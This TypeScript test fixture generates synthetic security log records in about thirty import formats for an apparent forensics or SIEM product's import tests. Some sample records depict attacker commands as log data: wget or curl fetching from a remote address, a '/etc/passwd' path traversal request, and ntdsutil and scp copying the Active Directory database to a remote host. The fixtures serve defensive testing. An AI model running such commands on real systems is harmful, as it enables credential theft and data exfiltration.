// One small native record per import format, as a function of the few values the import laws vary.
//
// The record is what the product's own exporter writes, cut to the fields its importer reads. A law
// then asks the same question of every format. To cover a new importer, add one entry here.

/** What the laws vary. Everything else in a record is the same on every row. */
export interface Row {
  /** The machine the record is about. */
  host: string;
  /** A remote address, or any other value the record tells apart from its neighbour. */
  addr: string;
  /** Minutes after 12:00 on the sample day. */
  minute: number;
}

export interface ImportSample {
  kind: string;
  file: string;
  /** False for a format whose record names no machine. */
  hasHost: boolean;
  /** False for a format whose record has no free value to vary. */
  hasAddr: boolean;
  /** The whole file holding these records, in this order. */
  render(rows: readonly Row[]): string;
}

const DAY = Date.UTC(2026, 4, 14, 12);
const at = (r: Row): Date => new Date(DAY + r.minute * 60_000);
const iso = (r: Row): string => at(r).toISOString();
const secs = (r: Row): number => at(r).getTime() / 1000;
const clock = (r: Row): string => iso(r).slice(11, 19);

const ndjson = (row: (r: Row) => object) => (rows: readonly Row[]) =>
  rows.map((r) => JSON.stringify(row(r))).join("\n") + "\n";
const array = (row: (r: Row) => object) => (rows: readonly Row[]) => JSON.stringify(rows.map(row));
const lines =
  (row: (r: Row) => string, head = "") =>
  (rows: readonly Row[]) =>
    head + rows.map(row).join("\n") + "\n";
const csv = (head: string, row: (r: Row) => readonly string[]) =>
  lines(
    (r) =>
      row(r)
        .map((v) => `"${v.replaceAll('"', '""')}"`)
        .join(","),
    `${head}\n`,
  );

type Options = { hasHost?: boolean; hasAddr?: boolean };
const sample = (
  kind: string,
  file: string,
  render: ImportSample["render"],
  { hasHost = true, hasAddr = true }: Options = {},
): ImportSample => ({ kind, file, render, hasHost, hasAddr });

export const IMPORT_SAMPLES: readonly ImportSample[] = [
  sample(
    "siem",
    "winlogbeat.json",
    array((r) => ({
      "@timestamp": iso(r),
      log_name: "Security",
      computer_name: r.host,
      event_id: 4625,
      event_data: { TargetUserName: "alice", LogonType: "3", IpAddress: r.addr },
    })),
  ),
  sample(
    "chainsaw",
    "chainsaw.json",
    ndjson((r) => ({
      EventTime: iso(r),
      Detection: "Suspicious Encoded PowerShell",
      Severity: "high",
      "Rule Group": "Sigma",
      Computer: r.host,
      Channel: "Microsoft-Windows-Sysmon/Operational",
      EventID: 1,
      SystemData: { EventID: 1 },
      EventData: { Image: "C:\\Windows\\Temp\\run.exe", CommandLine: `run.exe --to ${r.addr}` },
      Authors: ["test"],
    })),
  ),
  sample(
    "hayabusa",
    "hayabusa.csv",
    csv("Timestamp,RuleTitle,Level,Computer,Channel,EventID,RecordID,Details", (r) => [
      iso(r),
      "Suspicious Service Installed",
      "high",
      r.host,
      "Sys",
      "7045",
      String(1000 + r.minute),
      `Svc: updater ¦ Path: C:\\Windows\\Temp\\run.exe --to ${r.addr}`,
    ]),
  ),
  sample(
    "ecar",
    "ecar.json",
    ndjson((r) => ({
      timestamp_ms: at(r).getTime(),
      hostname: r.host,
      object: "FLOW",
      action: "CONNECT",
      properties: { src_ip: "192.0.2.200", dst_ip: r.addr, dst_port: 443 },
    })),
  ),
  sample(
    "velociraptor",
    "netstat.json",
    ndjson((r) => ({
      _Source: "Windows.Network.Netstat",
      Fqdn: r.host,
      Timestamp: iso(r),
      Pid: 4242,
      Name: "run.exe",
      Status: "ESTAB",
      "Laddr.IP": "192.0.2.200",
      "Laddr.Port": 50123,
      "Raddr.IP": r.addr,
      "Raddr.Port": 443,
    })),
  ),
  sample(
    "securityonion",
    "so.json",
    array((r) => ({
      _id: `so-${r.minute}`,
      _index: "so:.ds-logs-suricata-so-2026.05.14-000001",
      _Source: "Security Onion Alerts",
      "@timestamp": iso(r),
      "event.module": "suricata",
      "event.severity_label": "high",
      "rule.name": "ET MALWARE test beacon",
      "observer.name": r.host,
      "source.ip": "192.0.2.200",
      "destination.ip": r.addr,
      "destination.port": 443,
    })),
    { hasHost: false },
  ),
  sample(
    "network",
    "eve.json",
    ndjson((r) => ({
      timestamp: iso(r),
      event_type: "alert",
      src_ip: "192.0.2.200",
      src_port: 50123,
      dest_ip: r.addr,
      dest_port: 443,
      proto: "TCP",
      alert: { signature: "ET MALWARE test beacon", signature_id: 2000001, severity: 1, category: "Malware" },
    })),
    { hasHost: false },
  ),
  sample(
    "okta",
    "okta.json",
    array((r) => ({
      uuid: `evt-${r.minute}`,
      published: iso(r),
      eventType: "user.mfa.factor.deactivate",
      displayMessage: "Reset factor for user",
      severity: "WARN",
      actor: { id: "00u1", type: "User", alternateId: "alice@example.com", displayName: "Alice" },
      client: { ipAddress: r.addr },
      outcome: { result: "SUCCESS" },
    })),
    { hasHost: false },
  ),
  sample(
    "mdehunting",
    "mde.json",
    array((r) => ({
      Timestamp: iso(r),
      ActionType: "ConnectionSuccess",
      DeviceName: r.host,
      RemoteIP: r.addr,
      RemotePort: 443,
      InitiatingProcessFileName: "run.exe",
    })),
  ),
  sample(
    "sentinellinux",
    "syslog.json",
    array((r) => ({
      TimeGenerated: iso(r),
      Computer: r.host,
      HostName: r.host,
      Facility: "auth",
      SeverityLevel: "info",
      ProcessName: "sshd",
      SyslogMessage: `Failed password for root from ${r.addr} port 51542 ssh2`,
      Type: "Syslog",
    })),
  ),
  sample(
    "gws",
    "gws.json",
    ndjson((r) => ({
      kind: "admin#reports#activity",
      id: { time: iso(r), uniqueQualifier: String(r.minute), applicationName: "login" },
      actor: { email: "alice@example.com" },
      ipAddress: r.addr,
      events: [{ type: "login", name: "suspicious_login" }],
    })),
    { hasHost: false },
  ),
  sample(
    "aws",
    "cloudtrail.json",
    (rows) =>
      JSON.stringify({
        Records: rows.map((r) => ({
          eventVersion: "1.08",
          eventID: `ct-${r.minute}`,
          eventTime: iso(r).replace(".000", ""),
          eventName: "StopLogging",
          eventSource: "cloudtrail.amazonaws.com",
          awsRegion: "us-east-1",
          sourceIPAddress: r.addr,
          userIdentity: { type: "IAMUser", userName: "alice", accountId: "111122223333" },
        })),
      }),
    { hasHost: false },
  ),
  sample(
    "awsflowlog",
    "flow.log",
    lines(
      (r) =>
        `2 111122223333 eni-0a1b2c3d 192.0.2.200 ${r.addr} 50123 443 6 20 4249 ${secs(r)} ${secs(r) + 30} ACCEPT OK`,
    ),
    { hasHost: false },
  ),
  sample(
    "cloud",
    "gcp.json",
    array((r) => ({
      insertId: `gcp-${r.minute}`,
      timestamp: iso(r),
      logName: "projects/test/logs/cloudaudit.googleapis.com%2Factivity",
      protoPayload: {
        methodName: "google.iam.admin.v1.CreateServiceAccountKey",
        serviceName: "iam.googleapis.com",
        authenticationInfo: { principalEmail: "alice@example.com" },
        requestMetadata: { callerIp: r.addr },
      },
    })),
    { hasHost: false },
  ),
  sample(
    "k8s",
    "audit.json",
    ndjson((r) => ({
      kind: "Event",
      apiVersion: "audit.k8s.io/v1",
      auditID: `k8s-${r.minute}`,
      level: "RequestResponse",
      stage: "ResponseComplete",
      requestReceivedTimestamp: iso(r),
      stageTimestamp: iso(r),
      user: { username: "alice" },
      sourceIPs: [r.addr],
      verb: "create",
      objectRef: { resource: "pods", subresource: "exec", namespace: "prod", name: "api" },
      responseStatus: { code: 200 },
    })),
    { hasHost: false },
  ),
  sample(
    "osquery",
    "osqueryd.results.log",
    ndjson((r) => ({
      name: "process_events",
      hostIdentifier: r.host,
      calendarTime: at(r).toUTCString(),
      unixTime: secs(r),
      epoch: 0,
      counter: 1,
      action: "added",
      columns: { pid: "1234", path: "/usr/bin/wget", cmdline: `wget http://${r.addr}/a`, uid: "0" },
    })),
  ),
  sample(
    "plaso",
    "timeline.csv",
    csv("datetime,timestamp_desc,source,source_long,message,parser,display_name,tag", (r) => [
      iso(r).replace("Z", "000+00:00"),
      "Creation Time",
      "FILE",
      "File stat",
      `C:/Windows/Temp/run.exe downloaded from ${r.addr}`,
      "filestat",
      "TSK:/Windows/Temp/run.exe",
      "-",
    ]),
    { hasHost: false },
  ),
  sample(
    "auditd",
    "audit.log",
    lines((r) => {
      const id = `msg=audit(${secs(r)}.000:${100 + r.minute}):`;
      return [
        `node=${r.host} type=SYSCALL ${id} arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=2 auid=1000 uid=0 gid=0 tty=pts0 ses=3 comm="curl" exe="/usr/bin/curl" key="exec"`,
        `node=${r.host} type=EXECVE ${id} argc=2 a0="curl" a1="http://${r.addr}/a"`,
      ].join("\n");
    }),
  ),
  sample(
    "journald",
    "journal.json",
    ndjson((r) => ({
      __REALTIME_TIMESTAMP: String(at(r).getTime() * 1000),
      PRIORITY: "6",
      MESSAGE: `Failed password for root from ${r.addr} port 51542 ssh2`,
      SYSLOG_IDENTIFIER: "sshd",
      _HOSTNAME: r.host,
      _COMM: "sshd",
      _EXE: "/usr/sbin/sshd",
    })),
  ),
  sample(
    "sysdig",
    "falco.json",
    ndjson((r) => ({
      time: iso(r),
      rule: "Outbound connection from a container",
      priority: "Warning",
      output: `Connection to ${r.addr} (user=root proc=bash)`,
      hostname: r.host,
      tags: ["container", "T1059"],
      output_fields: { "proc.name": "bash", "fd.rip": r.addr, "user.name": "root" },
    })),
  ),
  sample(
    "wazuh",
    "alerts.json",
    ndjson((r) => ({
      timestamp: iso(r).replace("Z", "+0000"),
      id: `${secs(r)}.1`,
      rule: { level: 10, description: "Multiple authentication failures", id: "5712", groups: ["sshd"] },
      agent: { id: "001", name: r.host },
      data: { srcip: r.addr },
    })),
  ),
  sample(
    "snort",
    "snort_alert.log",
    lines(
      (r) =>
        `05/14-${clock(r)}.500 [**] [1:2009714:9] ET WEB_SERVER test attempt [**] [Classification: web-application-attack] [Priority: 1] {TCP} 192.0.2.200:60278 -> ${r.addr}:80`,
    ),
    { hasHost: false },
  ),
  sample(
    "combinedlog",
    "access.log",
    lines(
      (r) =>
        `${r.addr} - - [14/May/2026:${clock(r)} +0000] "GET /../../etc/passwd HTTP/1.1" 200 524 "-" "curl/8.4.0"`,
    ),
    { hasHost: false },
  ),
  sample(
    "asa",
    "asa.log",
    lines(
      (r) =>
        `<164>May 14 ${clock(r)} ${r.host} %ASA-4-106023: Deny tcp src outside:${r.addr}/51542 dst inside:192.0.2.200/22 by access-group "outside_in"`,
    ),
  ),
  sample(
    "fortigate",
    "fortigate.log",
    lines(
      (r) =>
        `date=2026-05-14 time=${clock(r)} devname="${r.host}" devid="FGT60F0000000000" logid="0419016384" type="utm" subtype="ips" level="alert" severity="high" srcip=${r.addr} srcport=51542 dstip=192.0.2.200 dstport=443 proto=6 action="detected" attack="Test.Exploit" attackid=1`,
    ),
  ),
  sample(
    "syslog",
    "auth.log",
    lines(
      (r) =>
        `<86>1 ${iso(r)} ${r.host} sshd 161779 - - Failed password for invalid user admin from ${r.addr} port 41022 ssh2`,
    ),
  ),
  sample(
    "nuclei",
    "nuclei.json",
    ndjson((r) => ({
      "template-id": "test-rce",
      info: { name: "Test RCE", severity: "critical" },
      type: "http",
      host: `http://${r.addr}`,
      "matched-at": `http://${r.addr}/a`,
      ip: r.addr,
      timestamp: iso(r),
    })),
    { hasHost: false },
  ),
  sample(
    "exporterflow",
    "flows.ndjson",
    ndjson((r) => ({
      first: iso(r).slice(0, -1),
      last: iso(r).slice(0, -1),
      received: iso(r).slice(0, -1),
      proto: 6,
      src4_addr: "192.0.2.200",
      dst4_addr: r.addr,
      src_port: 50123,
      dst_port: 443,
      in_bytes: 1000,
      in_packets: 10,
      export_sysid: 1,
    })),
    { hasHost: false },
  ),
  sample(
    "guardduty",
    "guardduty.json",
    (rows) =>
      JSON.stringify({
        Findings: rows.map((r) => ({
          SchemaVersion: "2.0",
          AccountId: "111122223333",
          Region: "us-east-1",
          Id: `gd-${r.minute}`,
          Arn: `arn:aws:guardduty:us-east-1:111122223333:detector/d/finding/gd-${r.minute}`,
          Type: "UnauthorizedAccess:IAMUser/MaliciousIPCaller.Custom",
          Severity: 8,
          Title: "API called from a listed address",
          Description: "An API was called from a listed address.",
          CreatedAt: iso(r),
          UpdatedAt: iso(r),
          Resource: { ResourceType: "AccessKey", AccessKeyDetails: { UserName: "alice" } },
          Service: {
            ServiceName: "guardduty",
            EventFirstSeen: iso(r),
            EventLastSeen: iso(r),
            Count: 1,
            Action: {
              ActionType: "AWS_API_CALL",
              AwsApiCallAction: {
                Api: "ListBuckets",
                ServiceName: "s3.amazonaws.com",
                RemoteIpDetails: { IpAddressV4: r.addr },
              },
            },
          },
        })),
      }),
    { hasHost: false },
  ),
  sample(
    "m365",
    "ual.json",
    array((r) => ({
      CreationDate: iso(r),
      Operation: "New-InboxRule",
      Workload: "Exchange",
      UserIds: "alice@example.com",
      AuditData: JSON.stringify({
        Id: `ual-${r.minute}`,
        CreationTime: iso(r).slice(0, 19),
        Operation: "New-InboxRule",
        Workload: "Exchange",
        UserId: "alice@example.com",
        ClientIP: r.addr,
        Parameters: [{ Name: "DeleteMessage", Value: "True" }],
      }),
    })),
    { hasHost: false },
  ),
];

/** A second form of a sampled format, asked the same laws. Same kind, its own file name. */
export const VARIANT_SAMPLES: readonly ImportSample[] = [
  sample(
    "asa",
    "asa-dated.log",
    lines(
      (r) =>
        `May 14 2026 ${clock(r)} ${r.host} : %ASA-4-106023: Deny tcp src outside:${r.addr}/51542 dst inside:192.0.2.200/22 by access-group "outside_in"`,
    ),
  ),
];

/** What makes a sample's case ids its own: the kind, plus the file name for a second form. */
export const sampleId = (s: ImportSample): string =>
  VARIANT_SAMPLES.includes(s) ? `${s.kind}-${s.file.replace(".", "-")}` : s.kind;

/** Records the content tagger grades and tags, so a way in that skips it shows. */
export const TAGGED_SAMPLES: readonly ImportSample[] = [
  sample(
    "siem",
    "process.json",
    array((r) => ({
      "@timestamp": iso(r),
      log_name: "Security",
      computer_name: r.host,
      event_id: 4688,
      event_data: {
        SubjectUserName: "alice",
        NewProcessName: "C:\\Windows\\System32\\ntdsutil.exe",
        CommandLine: `ntdsutil "ac i ntds" "ifm" "create full \\\\${r.addr}\\share" q q`,
      },
    })),
  ),
  sample(
    "auditd",
    "commands.log",
    lines((r) => {
      const id = `msg=audit(${secs(r)}.000:${100 + r.minute}):`;
      return [
        `node=${r.host} type=SYSCALL ${id} arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=2 auid=1000 uid=0 gid=0 tty=pts0 ses=3 comm="scp" exe="/usr/bin/scp" key="exec"`,
        `node=${r.host} type=EXECVE ${id} argc=3 a0="scp" a1="/tmp/ntds.dit" a2="${r.addr}:/tmp"`,
      ].join("\n");
    }),
  ),
];

/**
 * Formats with no sample yet, so the import laws do not reach them. This list only gets shorter: give a
 * format a sample above and take it out. importLaws.test.ts holds its length. "csv" and "log" are read by the AI, which the laws run without.
 */
export const WITHOUT_A_SAMPLE: readonly string[] = (
  "thor evtxxml crowdstrike socrates kape cybertriage hindsight macos leapp graph " +
  "azureflowlog azuretraffic gcpflowlog azurestoragelog azureappgateway diskimagelog " +
  "sandbox memory wer linuxpersist macospersist rclone email azuredns thehive bashhistory " +
  "pstranscript yara panos csv log bulkextractorurl bulkextractorcarved flossresult " +
  "caparesult olevbaresult sqliterowstate mobsfpermission macfsevent macspotlightusage " +
  "macloginitem cloudsnapshot "
)
  .trim()
  .split(" ");
